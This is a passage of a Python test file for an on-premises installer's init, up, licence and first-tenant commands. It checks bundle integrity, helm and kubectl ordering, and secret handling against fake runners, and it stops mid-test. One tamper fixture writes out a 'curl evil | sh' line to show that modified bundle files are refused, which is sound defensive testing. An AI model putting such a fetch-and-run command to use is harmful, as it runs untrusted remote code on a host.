# The tests drive single steps directly (`_backup`, `_rollouts`) and pass a step's ok positionally.
# ruff: noqa: SLF001, FBT003
"""`supportx-install init`, `up` and the licence commands (POC, Haider 12-11; WP-014c).

No server and no cluster: the host is a fake, every outside tool is a fake runner that records
its commands, and the bundle is a folder with its signed listing (the signature check is
`verify`'s, tested in test_verify.py).
"""

import argparse
import hashlib
import io
import json
import re
import sys
import tarfile
from collections.abc import Sequence
from pathlib import Path
from typing import Any

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import install_cluster as ic
import install_licence as il
import install_steps as st
import supportx_install as si

DIGEST = "sha256:" + "a" * 64
WEB = "deployment.apps/supportx-web"
REPO = "ghcr.io/extravis-islamabad/supportx-onprem-{}"


class Fake:
    """A runner: answers by the first word(s) of a command, and records every command."""

    def __init__(self, answers: dict[str, tuple[int, str]] | None = None) -> None:
        self.answers = answers or {}
        self.commands: list[list[str]] = []
        self.stdin: list[bytes | None] = []

    def __call__(self, command: Sequence[str], *, stdin: bytes | None = None) -> tuple[int, str]:
        self.commands.append(list(command))
        self.stdin.append(stdin)
        text = " ".join(command)
        for prefix, answer in self.answers.items():
            if prefix in text:
                return answer
        if command[:1] == ["timedatectl"]:
            return 0, "yes\n"
        return 0, ""


def host(**changes: Any) -> ic.Host:  # noqa: ANN401 - a field's value
    values: dict[str, Any] = {
        "cpus": lambda: 8,
        "memory": lambda: 31 * 1024**3,
        "free_disk": lambda _p: 220 * 10**9,
        "kernel": lambda: "6.8.0-45-generic",
        "port_free": lambda _p: True,
        "arch": lambda: "amd64",
        "is_root": lambda: True,
    }
    values.update(changes)
    return ic.Host(**values)


def bundle(tmp_path: Path, files: dict[str, bytes], version: str = "1.0.0") -> ic.Bundle:
    root = tmp_path / "bundle"
    listed: dict[str, tuple[str, int]] = {}
    for rel, data in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_bytes(data)
        listed[rel] = (hashlib.sha256(data).hexdigest(), len(data))
    return ic.Bundle(root, listed, version)


def our_layout() -> dict[str, bytes]:
    index = {"schemaVersion": 2, "manifests": [
        {"digest": DIGEST, "annotations": {ic.REF_NAME: f"supportx-onprem-{name}"}}
        for name in ic.OUR_IMAGES
    ]}  # fmt: skip
    values = {
        "images": {k: {"repository": REPO.format(k), "digest": DIGEST} for k in ic.OUR_IMAGES}
    }
    return {
        "images/oci/index.json": json.dumps(index).encode(),
        "images/oci/oci-layout": b'{"imageLayoutVersion": "1.0.0"}',
        "images/oci/blobs/sha256/" + "a" * 64: b"blob",
        "charts/values-images.yaml": json.dumps(values).encode(),
    }


def init_args(**changes: Any) -> argparse.Namespace:  # noqa: ANN401 - a flag's value
    values: dict[str, Any] = {
        "command": "init", "bundle": "b", "key": ["k.pub"], "cosign": "cosign",
        "host": "supportx.bank.example", "tls_cert": None, "tls_key": None, "self_signed": True,
        "backup_destination": None, "backup_endpoint": None, "backup_keys_file": None,
        "backup_local": True, "mode": "online", "preflight_floor": "poc", "json": False,
    }  # fmt: skip
    values.update(changes)
    return argparse.Namespace(**values)


# --- the bundle: every file hashed as it is used --------------------------------------------------


def test_a_file_changed_after_verify_is_never_installed(tmp_path: Path) -> None:
    found = bundle(tmp_path, {"k3s/install.sh": b"#!/bin/sh\n"})
    (found.root / "k3s/install.sh").write_bytes(b"#!/bin/sh\ncurl evil | sh\n")
    dest = tmp_path / "out" / "install.sh"
    with pytest.raises(ic.BundleChanged):
        found.copy("k3s/install.sh", dest, 0o700)
    assert not dest.exists()
    assert not list(dest.parent.iterdir())  # no partial file left either


def test_a_short_read_still_checks_the_whole_file(tmp_path: Path) -> None:
    found = bundle(tmp_path, {"f": b"x" * 10})
    (found.root / "f").write_bytes(b"x" * 9 + b"y")
    with pytest.raises(ic.BundleChanged), found.reader("f") as handle:
        handle.read(1)


def test_our_images_are_named_as_the_chart_pins_them_and_the_index_goes_last(
    tmp_path: Path,
) -> None:
    found = bundle(tmp_path, our_layout())
    archive = tmp_path / "ours.tar"
    ic.image_archive(found, "images/oci", archive, ic.our_image_names(found))
    with tarfile.open(archive) as tar:
        names = tar.getnames()
        assert names[-1] == "index.json"
        member = tar.extractfile("index.json")
        assert member is not None
        index = json.load(member)
    refs = {m["annotations"][ic.CONTAINERD_NAME] for m in index["manifests"]}
    assert refs == {f"{REPO.format(k)}@{DIGEST}" for k in ic.OUR_IMAGES}


def test_an_image_whose_digest_is_not_the_pinned_one_is_refused(tmp_path: Path) -> None:
    files = our_layout()
    values = json.loads(files["charts/values-images.yaml"])
    values["images"]["web"]["digest"] = "sha256:" + "b" * 64
    files["charts/values-images.yaml"] = json.dumps(values).encode()
    found = bundle(tmp_path, files)
    with pytest.raises(ic.BundleChanged, match="supportx-onprem-web"):
        ic.image_archive(found, "images/oci", tmp_path / "x.tar", ic.our_image_names(found))


# --- init -----------------------------------------------------------------------------------------


def test_a_small_server_is_refused_before_any_change_with_every_reason(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(ic, "load_bundle", lambda *_: bundle(tmp_path, {}))
    run = Fake({"timedatectl": (0, "no\n"), "systemctl": (3, "")})  # k3s not running yet
    small = host(cpus=lambda: 4, free_disk=lambda _p: 150 * 10**9, port_free=lambda p: p != 443)
    answer = ic.init(init_args(), small, run)
    assert answer.exit_code() == st.REFUSED
    failed = {s.name for s in answer.steps if not s.ok}
    assert failed == {"cpu", "disk", "ports", "clock"}
    # Nothing but looking: no download, no k3s, no kubectl.
    assert {c[0] for c in run.commands} <= {"systemctl", "timedatectl"}


def test_not_root_or_bad_flags_are_refused() -> None:
    assert ic.init(init_args(), host(is_root=lambda: False), Fake()).exit_code() == st.REFUSED
    for bad in (
        {"host": "Not A Host"},
        {"self_signed": False},  # neither a certificate nor self-signed
        {"backup_local": False},  # no target and no opt-out
        {"backup_destination": "s3://b/p"},  # a target AND --backup-local
        {"mode": "offline"},  # after the POC
    ):
        answer = ic.init(init_args(**bad), host(), Fake())
        assert answer.exit_code() == st.REFUSED, bad


def test_an_http_backup_endpoint_is_refused(tmp_path: Path) -> None:
    keys = tmp_path / "keys"
    keys.write_text("ACCESS_KEY_ID=a\nACCESS_SECRET_KEY=b\n")
    args = init_args(backup_local=False, backup_destination="s3://bank-backups/supportx",
                     backup_endpoint="http://s3.bank", backup_keys_file=str(keys))  # fmt: skip
    assert ic.init(args, host(), Fake()).exit_code() == st.REFUSED


def test_backup_keys_go_from_the_file_never_the_command_line(tmp_path: Path) -> None:
    keys = tmp_path / "keys"
    keys.write_text("ACCESS_KEY_ID=AKIAEXAMPLE\nACCESS_SECRET_KEY=topsecret\n")
    args = init_args(backup_local=False, backup_destination="s3://bank-backups/supportx",
                     backup_endpoint="https://s3.bank", backup_keys_file=str(keys))  # fmt: skip
    run = Fake({"get secret supportx-backup-s3": (1, "NotFound")})
    answer = st.Answer("init")
    assert ic._backup(answer, args, run) is not None
    flat = " ".join(" ".join(c) for c in run.commands)
    assert "topsecret" not in flat
    assert "AKIAEXAMPLE" not in flat
    assert f"--from-env-file={keys}" in flat


def test_backup_local_says_plainly_it_does_not_survive_the_server() -> None:
    answer = st.Answer("init")
    assert ic._backup(answer, init_args(), Fake()) == {}
    assert "do not survive losing the server" in answer.steps[0].detail


def test_helm_with_another_sha256_is_refused(tmp_path: Path) -> None:
    def fake(command: Sequence[str], *, stdin: bytes | None = None) -> tuple[int, str]:
        del stdin
        if command[0] == "curl":
            Path(command[command.index("-o") + 1]).write_bytes(b"not helm")
            return 0, ""
        return 1, ""

    answer = st.Answer("init")
    assert not ic._install_helm(answer, "amd64", fake, tmp_path)
    assert "not the pinned one" in answer.steps[-1].detail


# --- up -------------------------------------------------------------------------------------------


def test_site_values_name_the_host_the_certificate_and_the_backup_target() -> None:
    state = {"host": "sx.bank.example", "backup": {"destination": "s3://b/p",
             "endpoint": "https://s3.bank", "secret": ic.BACKUP_SECRET}}  # fmt: skip
    values = ic.site_values(state, licence_mode="licence_file")
    assert values["publicUrl"] == "https://sx.bank.example"
    assert values["routing"] == {"hostnames": ["sx.bank.example"],
                                 "tls": {"secretName": ic.TLS_SECRET}}  # fmt: skip
    assert values["app"] == {"entitlementProvider": "licence_file"}
    assert values["postgresql"]["cnpg"]["backup"]["credentialsSecret"] == ic.BACKUP_SECRET
    assert "postgresql" not in ic.site_values({"host": "h.x", "backup": {}}, licence_mode="x")


def test_each_rollout_is_waited_for_and_a_failure_names_it() -> None:
    listed = f"deployment.apps/supportx-api\nstatefulset.apps/supportx-clamav\n{WEB}"
    run = Fake({"get deploy,statefulset": (0, listed), f"rollout status {WEB}": (1, "timed out")})
    answer = st.Answer("up")
    assert not ic._rollouts(answer, run)
    assert answer.steps[-1].name == WEB
    waited = [c[-2] for c in run.commands if "rollout" in c]
    assert waited == ["deployment.apps/supportx-api", WEB]  # no ClamAV


FRESH = {
    "helm status supportx": (1, "Error: release: not found"),
    "get statefulset supportx-clamav": (1, "NotFound"),
}
DEPLOYED = json.dumps({"info": {"status": "deployed"}})


def _clamav_fields(*entries: dict[str, Any]) -> str:
    return json.dumps({"metadata": {"name": "supportx-clamav", "managedFields": list(entries)}})


HELM_OWNS = {"manager": "helm", "operation": "Apply",
             "fieldsV1": {"f:spec": {"f:replicas": {}, "f:template": {}}}}  # fmt: skip
SCALED = {"manager": "kubectl", "operation": "Update", "subresource": "scale",
          "fieldsV1": {"f:spec": {"f:replicas": {}}}}  # fmt: skip


def _up(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
    answers: dict[str, tuple[int, str]],
    *,
    rebind: bool = False,
) -> tuple[st.Answer, Fake]:
    chart = io.BytesIO()
    with tarfile.open(fileobj=chart, mode="w:gz") as tar:
        for name in ("values-single-node.yaml", "values-poc.yaml"):
            data = b"x: 1\n"
            info = tarfile.TarInfo(f"supportx/{name}")
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    files = {**our_layout(), "charts/supportx-1.0.0.tgz": chart.getvalue(),
             "charts/prereqs/index.json": b"[]"}  # fmt: skip
    found = bundle(tmp_path, files)
    monkeypatch.setattr(ic, "load_bundle", lambda *_: found)
    state = tmp_path / "install.json"
    st.write_state({"host": "sx.bank.example", "bundle": str(found.root), "keys": ["k"],
                    "cosign": "cosign", "mode": "online", "backup": {}}, state)  # fmt: skip
    monkeypatch.setattr(st, "STATE", state)
    run = Fake({**answers,
                "get deploy,statefulset": (0, "deployment.apps/supportx-api\n"),
                "get secret supportx-licence-seal": (0, "bGFzdHNlZW4="),
                "/api/v1/health": (0, "200 application/json"),
                "/api/v1/auth/me": (0, "401 application/problem+json")})  # fmt: skip
    args = argparse.Namespace(
        values=None, licence_mode="licence_file", json=False, rebind_licence=rebind
    )
    return ic.up(args, host(), run), run


def _helm_upgrades(run: Fake) -> list[list[str]]:
    return [c for c in run.commands if "upgrade" in c and "supportx" in c]


def _sets(command: list[str]) -> list[str]:
    return [command[i + 1] for i, a in enumerate(command) if a == "--set"]


def test_up_never_waits_on_helm_and_ends_at_the_licence(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    answer, run = _up(monkeypatch, tmp_path, FRESH)
    assert answer.ok, answer.steps
    # One helm revision only: a second one rolls the API pods (they wait on that revision's
    # migrate Job), which missed its deadline on CI's floor (rehearsal 49016257949, 12-12).
    (helm,) = _helm_upgrades(run)
    # #869's order (lane A's trial 8): no ClamAV pod + --wait, so the hooks find the database;
    # then ClamAV is started by `kubectl scale`, never waited on.
    assert "--wait" in helm
    assert _sets(helm) == ["licence.activation.onUpgrade=init", "clamav.replicas=0"]
    joined = [" ".join(c) for c in run.commands]
    assert not [c for c in joined if "--force" in c or "--reuse-values" in c]
    assert not [c for c in joined if " patch " in c]  # a fresh install hands nothing over
    scale = ["kubectl", "-n", "supportx", "scale", "statefulset/supportx-clamav", "--replicas=1"]
    assert scale in run.commands
    helm_at, scale_at = joined.index(" ".join(helm)), joined.index(" ".join(scale))
    rollout_at = next(i for i, c in enumerate(joined) if "rollout status" in c)
    assert helm_at < scale_at < rollout_at
    files_given = [Path(helm[i + 1]).name for i, a in enumerate(helm) if a == "-f"]
    assert files_given == ["values-single-node.yaml", "values-poc.yaml", "values-images.yaml",
                           "values-site.yaml"]  # fmt: skip
    assert [s.detail for s in answer.steps if s.name == "clamav started"] == ["1 copy"]
    assert answer.next[-1].startswith("supportx-install first-tenant")
    assert "signatures" not in " ".join(answer.next)  # online: ClamAV fetches its own
    # up reads no licence state, so a licensed re-run prints them too: each says when it applies.
    assert [line.rsplit("(", 1)[-1] for line in answer.next] == [
        "no licence yet: send it to Extravis; you get a signed licence back)",
        "no licence yet, or a renewal)",
        "no tenant yet)",
    ]


def test_a_second_up_with_helm_owning_replicas_needs_no_handover(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    answers = {"helm status supportx": (0, DEPLOYED),
               "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS))}  # fmt: skip
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert answer.ok, answer.steps
    (helm,) = _helm_upgrades(run)
    assert _sets(helm) == ["licence.activation.onUpgrade=init", "clamav.replicas=0"]
    assert [
        "kubectl",
        "-n",
        "supportx",
        "scale",
        "statefulset/supportx-clamav",
        "--replicas=1",
    ] in run.commands
    assert not [c for c in run.commands if "patch" in c]
    started = [s.detail for s in answer.steps if s.name == "clamav started"]
    assert started == ["1 copy again (stopped during the upgrade, as on every re-run)"]


def test_replicas_kubectl_scaled_go_back_to_helm_and_nothing_else_moves(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    status = {"manager": "k3s", "operation": "Update", "subresource": "status",
              "fieldsV1": {"f:status": {"f:replicas": {}}}}  # fmt: skip
    answers = {
        "helm status supportx": (0, DEPLOYED),
        "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS, status, SCALED)),
    }
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert answer.ok, answer.steps
    (patch,) = [c for c in run.commands if "patch" in c]
    assert patch[:7] == ["kubectl", "-n", "supportx", "patch", "statefulset", "supportx-clamav",
                         "--type=json"]  # fmt: skip
    assert json.loads(patch[-1]) == [
        {"op": "test", "path": "/metadata/managedFields/2/manager", "value": "kubectl"},
        {"op": "remove", "path": "/metadata/managedFields/2"},
    ]  # only kubectl's replicas entry; k3s's status entry and helm's are left alone
    assert [s.detail for s in answer.steps if s.name == "clamav replicas"] == [
        "back to helm for the upgrade (was kubectl's)"
    ]
    joined = [" ".join(c) for c in run.commands]
    scale = "kubectl -n supportx scale statefulset/supportx-clamav --replicas=1"
    # Every re-run: hand replicas back, upgrade with ClamAV at 0, scale it again.
    assert joined.index(" ".join(patch)) < joined.index(" ".join(_helm_upgrades(run)[0]))
    assert joined.index(" ".join(_helm_upgrades(run)[0])) < joined.index(scale)
    assert not [c for c in joined if "--force" in c]


def test_replicas_owned_together_with_other_fields_are_refused_not_forced(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    edited = {"manager": "kubectl-edit", "operation": "Update",
              "fieldsV1": {"f:spec": {"f:replicas": {}, "f:template": {}}}}  # fmt: skip
    answers = {
        "helm status supportx": (0, DEPLOYED),
        "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS, edited)),
    }
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert not answer.ok
    assert answer.steps[-1].detail == "also changed by kubectl-edit: ask Extravis"
    assert not _helm_upgrades(run)
    assert not [c for c in run.commands if "patch" in c]


def test_up_after_a_failed_up_resumes_the_activation_on_its_first_upgrade(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    failed = json.dumps({"info": {"status": "failed"}})
    answers = {
        "helm status supportx": (0, failed),
        "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS)),
    }
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert answer.ok, answer.steps
    (helm,) = _helm_upgrades(run)
    # The activation hook renders on an upgrade only with onUpgrade=init; init reads a key that
    # is there and never replaces it, so this resumes a stopped first activation or does nothing.
    assert "licence.activation.onUpgrade=init" in _sets(helm)
    assert "licence.activation.onUpgrade=rebind" not in " ".join(" ".join(c) for c in run.commands)
    assert [
        "kubectl",
        "-n",
        "supportx",
        "scale",
        "statefulset/supportx-clamav",
        "--replicas=1",
    ] in run.commands


# The activation Job's creation time: made by this run's hook, or kept from an earlier `up`.
THIS_RUN = "2999-01-01T00:00:00Z"
EARLIER_RUN = "2020-01-01T00:00:00Z"


def test_a_missing_key_with_its_record_stops_up_for_a_deliberate_rebind(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    # Lane C's #913 review: init refuses to re-key a recorded installation (rebind_needed); up
    # names that, and what to do, instead of a bare helm failure.
    hook_log = 'starting\n{"error": "rebind_needed"}\n'
    answers = {
        "helm status supportx": (0, DEPLOYED),
        "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS)),
        "clamav.replicas=0": (1, "Error: UPGRADE FAILED: post-upgrade hooks failed"),
        "get job supportx-licence-activate": (0, THIS_RUN),
        "logs job/supportx-licence-activate": (0, hook_log),
    }
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert not answer.ok
    assert answer.steps[-1].name == "licence key"
    assert answer.steps[-1].detail == ic.REBIND_NEEDED
    for words in ("support-bundle", "--rebind-licence", "activation-request", "re-issues"):
        assert words in ic.REBIND_NEEDED
    assert len(_helm_upgrades(run)) == 1
    assert not [c for c in run.commands if "scale" in c]  # ClamAV not started on a refusal


REFUSALS = ["rebind_key_present", "key_mismatch", "key_corrupt", "cluster_unverified",
            "not_initialised", "key_forbidden"]  # fmt: skip


@pytest.mark.parametrize("code", REFUSALS)
def test_each_activation_refusal_has_its_own_line(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, code: str
) -> None:
    answers = {
        "helm status supportx": (0, DEPLOYED),
        "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS)),
        "clamav.replicas=0": (1, "Error: UPGRADE FAILED: post-upgrade hooks failed"),
        "get job supportx-licence-activate": (0, THIS_RUN),
        "logs job/supportx-licence-activate": (0, json.dumps({"error": code}) + "\n"),
    }
    answer, run = _up(monkeypatch, tmp_path, answers, rebind=True)
    assert answer.steps[-1].name == "licence key"
    detail = answer.steps[-1].detail
    if code in ic.ACTIVATION_REFUSED:
        assert detail == ic.ACTIVATION_REFUSED[code]
    else:
        assert f"({code};" in detail
        assert "support-bundle" in detail
    assert "helm failed" not in detail
    assert len(_helm_upgrades(run)) == 1


def test_a_refusal_kept_from_an_earlier_run_never_hides_this_runs_helm_error(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    # Lane C's #913 note b: an earlier up's activation failed (its Job kept); this run's helm
    # failed before its hook ran. helm's own error is the answer, not the old refusal.
    answers = {
        "helm status supportx": (0, DEPLOYED),
        "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS)),
        "clamav.replicas=0": (1, "Error: UPGRADE FAILED: resource not ready"),
        "get job supportx-licence-activate": (0, EARLIER_RUN),
        "logs job/supportx-licence-activate": (0, '{"error": "rebind_needed"}\n'),
    }
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert answer.steps[-1].name == "supportx"
    assert answer.steps[-1].detail == "helm failed: Error: UPGRADE FAILED: resource not ready"
    assert not [c for c in run.commands if c[:5] == ["kubectl", "-n", "supportx", "logs",
                                                      "job/supportx-licence-activate"]]  # fmt: skip


def test_any_other_helm_failure_is_reported_as_helm_said(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    answers = {
        **FRESH,
        "clamav.replicas=0": (1, "Error: INSTALLATION FAILED: timed out waiting"),
        "logs job/supportx-licence-activate": (1, "Error from server (NotFound)"),
    }
    answer, _ = _up(monkeypatch, tmp_path, answers)
    assert answer.steps[-1].name == "supportx"
    assert answer.steps[-1].detail == "helm failed: Error: INSTALLATION FAILED: timed out waiting"


def test_rebind_licence_is_the_operators_choice_and_only_on_the_first_call(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    answers = {"helm status supportx": (0, DEPLOYED),
               "get statefulset supportx-clamav": (0, _clamav_fields(HELM_OWNS))}  # fmt: skip
    answer, run = _up(monkeypatch, tmp_path, answers, rebind=True)
    assert answer.ok, answer.steps
    (helm,) = _helm_upgrades(run)
    assert _sets(helm) == ["licence.activation.onUpgrade=rebind", "clamav.replicas=0"]
    assert [
        "kubectl",
        "-n",
        "supportx",
        "scale",
        "statefulset/supportx-clamav",
        "--replicas=1",
    ] in run.commands


@pytest.mark.parametrize(
    ("status", "recovery"),
    [
        ("pending-install", "helm uninstall supportx -n supportx --wait, then supportx-install up"),
        ("pending-upgrade", "helm rollback supportx -n supportx --wait, then supportx-install up"),
        ("pending-rollback", "helm rollback supportx -n supportx --wait, then supportx-install up"),
    ],
)
def test_an_interrupted_helm_operation_stops_up_with_its_recovery(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, status: str, recovery: str
) -> None:
    answers = {"helm status supportx": (0, json.dumps({"info": {"status": status}}))}
    answer, run = _up(monkeypatch, tmp_path, answers)
    assert answer.refused
    assert answer.steps[-1].name == "release"
    assert answer.steps[-1].detail.startswith(
        f"an earlier helm operation was interrupted ({status}): run {recovery}"
    )
    assert not _helm_upgrades(run)


# --- licence and first tenant ---------------------------------------------------------------------


def test_a_licence_goes_in_on_stdin_and_a_large_file_is_refused(tmp_path: Path) -> None:
    licence = tmp_path / "licence.json"
    licence.write_bytes(b'{"payload": "x"}')
    run = Fake({"exec": (0, '{"state": "active", "outcome": "imported"}\n')})
    answer = il.import_licence(argparse.Namespace(file=str(licence)), run)
    assert answer.ok
    assert run.stdin == [b'{"payload": "x"}']
    assert run.commands[0][-3:] == ["workers.licence_check", "--import", "/dev/stdin"]
    licence.write_bytes(b"x" * (il.MAX_LICENCE + 1))
    assert il.import_licence(argparse.Namespace(file=str(licence)), Fake()).refused


@pytest.mark.parametrize(
    ("code", "words"),
    [("key_field_missing", "--rebind-licence"), ("key_corrupt", "don't rebind")],
)
def test_a_refused_activation_request_says_what_to_do(code: str, words: str) -> None:
    # Lane C's #924 note: a gone or corrupt key names its next step, not a bare code.
    run = Fake({"exec": (1, json.dumps({"error": code}) + "\n")})
    answer = il.activation_request(argparse.Namespace(out=None), run)
    assert not answer.ok
    detail = answer.steps[-1].detail
    assert detail.startswith(f"refused: {code}: ")
    assert words in detail
    assert "support-bundle" in detail


def test_a_refused_licence_shows_the_code() -> None:
    run = Fake({"exec": (1, 'log line\n{"error": "licence_older"}\n')})
    path = Path(__file__)  # any small readable file
    answer = il.import_licence(argparse.Namespace(file=str(path)), run)
    assert not answer.ok
    assert answer.steps[-1].detail == "refused: licence_older"


@pytest.fixture(autouse=True)
def _as_root(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(il, "_is_root", lambda: True)


def tenant_args(**changes: Any) -> argparse.Namespace:  # noqa: ANN401 - a flag's value
    values = {"name": "Bank", "slug": "bank", "admin_email": "it.admin@bank.example",
              "admin_first_name": "Aisha", "admin_last_name": "Khan",
              "org_domain": "bank.example", "reset_admin": False, "json": False}  # fmt: skip
    values.update(changes)
    return argparse.Namespace(**values)


INDEXES = {"spec": {"template": {
  "metadata": {"labels": {"app.kubernetes.io/name": "supportx",
                          "app.kubernetes.io/instance": "supportx",
                          "app.kubernetes.io/component": "indexes"}},
  "spec": {
    "serviceAccountName": "supportx-workload",
    "securityContext": {"runAsNonRoot": True, "runAsUser": 10001},
    "volumes": [{"name": "tmp", "emptyDir": {}}],
    "initContainers": [{"name": "wait-for-migrate"}],
    "containers": [{
        "name": "indexes", "image": "ghcr.io/x/supportx-onprem-backend@sha256:" + "a" * 64,
        "command": ["python", "-m", "workers.custom_field_indexes"],
        "env": [{"name": "SUPPORTX_MIGRATION_DATABASE_URL", "value": "postgresql://m@db/x"}],
        "envFrom": [{"configMapRef": {"name": "supportx-env"}}],
        "volumeMounts": [{"name": "tmp", "mountPath": "/tmp"}],  # noqa: S108 - a pod spec
        "securityContext": {"readOnlyRootFilesystem": True},
        "resources": {"limits": {"memory": "512Mi"}},
        "livenessProbe": {}, "ports": [{"containerPort": 9464}],
    }],
}}}}  # fmt: skip


def tenant_run(reply: dict[str, Any]) -> Fake:
    marked = {"answer": il.FIRST_TENANT_ANSWER, **reply}
    return Fake({"get deploy supportx-indexes": (0, json.dumps(INDEXES)),
                 "exec -i supportx-first-tenant": (0, json.dumps(marked) + "\n")})  # fmt: skip


def _exec(run: Fake) -> list[str]:
    (command,) = [c for c in run.commands if "exec" in c]
    return command


def test_first_tenant_runs_by_exec_in_an_idle_pod_of_its_own(
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Its own pod (the exec into the index worker was OOMKilled), whose own process only idles
    and prints nothing: the password comes back through exec, which is never a container log."""
    reply = {"tenant": "created", "admin": "created", "one_time_password": "Xy7-once"}
    run = tenant_run(reply)
    answer = il.first_tenant(tenant_args(), run)
    assert answer.ok
    (start,) = [c for c in run.commands if c[3:5] == ["run", "supportx-first-tenant"]]
    assert "-i" not in start  # the pod's process is never attached: its stdout is a log
    assert "--rm" not in start
    overrides = json.loads(next(a for a in start if a.startswith("--overrides="))[12:])
    pod = overrides["spec"]
    (container,) = pod["containers"]
    assert container["command"] == il.IDLE  # prints nothing, ever
    assert "stdin" not in container
    worker = INDEXES["spec"]["template"]["spec"]["containers"][0]  # type: ignore[index]
    for key in ("image", "env", "envFrom", "volumeMounts", "securityContext"):
        assert container[key] == worker[key], key
    assert container["resources"] == il.TENANT_POD_RESOURCES
    assert pod["activeDeadlineSeconds"] == il.POD_DEADLINE_SECONDS
    assert "initContainers" not in pod
    assert pod["restartPolicy"] == "Never"
    assert pod["automountServiceAccountToken"] is False
    labels = overrides["metadata"]["labels"]
    assert labels["app.kubernetes.io/name"] == labels["app.kubernetes.io/instance"] == "supportx"
    assert labels["app.kubernetes.io/component"] == "first-tenant"
    # The command: by exec, after Ready, the names passed, the address on stdin only.
    order = [" ".join(c) for c in run.commands]
    ready = next(i for i, c in enumerate(order) if "--for=condition=Ready" in c)
    executed = next(i for i, c in enumerate(order) if " exec -i " in c)
    assert ready < executed
    command = _exec(run)
    assert command[command.index("--") + 1 : command.index("--") + 4] == [
        "python", "-m", "workers.first_tenant"
    ]  # fmt: skip
    assert "--admin-first-name" in command
    assert command[command.index("--admin-first-name") + 1] == "Aisha"
    assert command[command.index("--admin-last-name") + 1] == "Khan"
    assert all("it.admin@bank.example" not in c for c in order)
    assert b"it.admin@bank.example" in run.stdin
    # Deleted at the end, after the exec.
    deleted = [i for i, c in enumerate(order) if "delete pod supportx-first-tenant" in c]
    assert deleted[-1] > executed
    assert any("--from=cronjob/supportx-sign-in-addresses" in c for c in run.commands)
    assert answer.print(False) == st.OK
    assert capsys.readouterr().out.count("Xy7-once") == 1
    answer.print(True)
    assert json.loads(capsys.readouterr().out)["one_time_password"] == "Xy7-once"


def test_the_pod_is_deleted_even_when_the_command_fails() -> None:
    run = Fake({"get deploy supportx-indexes": (0, json.dumps(INDEXES)),
                "exec -i supportx-first-tenant": (137, "command terminated")})  # fmt: skip
    assert not il.first_tenant(tenant_args(), run).ok
    order = [" ".join(c) for c in run.commands]
    executed = next(i for i, c in enumerate(order) if " exec -i " in c)
    assert any("delete pod supportx-first-tenant" in c for c in order[executed:])


@pytest.mark.parametrize(("first", "last"), [("", "Khan"), ("Aisha", ""), ("A" * 101, "Khan")])
def test_the_admins_names_are_required(first: str, last: str) -> None:
    run = Fake()
    answer = il.first_tenant(tenant_args(admin_first_name=first, admin_last_name=last), run)
    assert answer.refused
    assert run.commands == []


def test_first_tenant_refuses_a_domain_the_operator_did_not_confirm() -> None:
    for bad in (
        {"org_domain": "other.example"},
        {"slug": "Bank!"},
        {"admin_email": "not-an-email"},
    ):
        run = Fake()
        assert il.first_tenant(tenant_args(**bad), run).refused, bad
        assert run.commands == []


def test_reset_admin_is_explicit() -> None:
    run = tenant_run({"tenant": "unchanged", "admin": "unchanged"})
    il.first_tenant(tenant_args(), run)
    assert "--reset-admin" not in _exec(run)
    run = tenant_run({"tenant": "unchanged", "admin": "reset"})
    il.first_tenant(tenant_args(reset_admin=True), run)
    assert "--reset-admin" in _exec(run)


def test_every_command_is_listed(capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit):
        si.main(["--help"])
    out = capsys.readouterr().out
    for name in ("verify", "init", "up", "activation-request", "import-licence", "first-tenant",
                 "signatures", "trust"):  # fmt: skip
        assert name in out


@pytest.mark.parametrize("read_only", [False, True], ids=["writable", "read-only media"])
def test_running_from_the_bundle_writes_nothing(tmp_path: Path, read_only: bool) -> None:
    """Trial 2: a run from the bundle's installer/ folder left __pycache__ and verify refused.

    Writable is the case that broke (Python writes .pyc where it can); read-only media catches
    any other write the installer might attempt.
    """
    import shutil  # noqa: PLC0415 - this test only
    import stat  # noqa: PLC0415 - this test only
    import subprocess  # noqa: PLC0415 - this test only

    here = Path(__file__).resolve().parents[1]
    folder = tmp_path / "bundle" / "installer"
    folder.mkdir(parents=True)
    for name in ("supportx-install", *(p.name for p in here.glob("*.py"))):
        shutil.copy2(here / name, folder / name)
    before = sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*"))
    if read_only:
        for path in [*folder.iterdir(), folder, folder.parent]:
            path.chmod(path.stat().st_mode & ~(stat.S_IWUSR | stat.S_IWGRP | stat.S_IWOTH))
    try:
        for args in (["--help"], ["verify", "--bundle", str(folder.parent), "--key", "none.pub"]):
            done = subprocess.run(  # noqa: S603 - the wrapper, by path
                ["sh", str(folder / "supportx-install"), *args],  # noqa: S607
                capture_output=True, text=True, check=False,
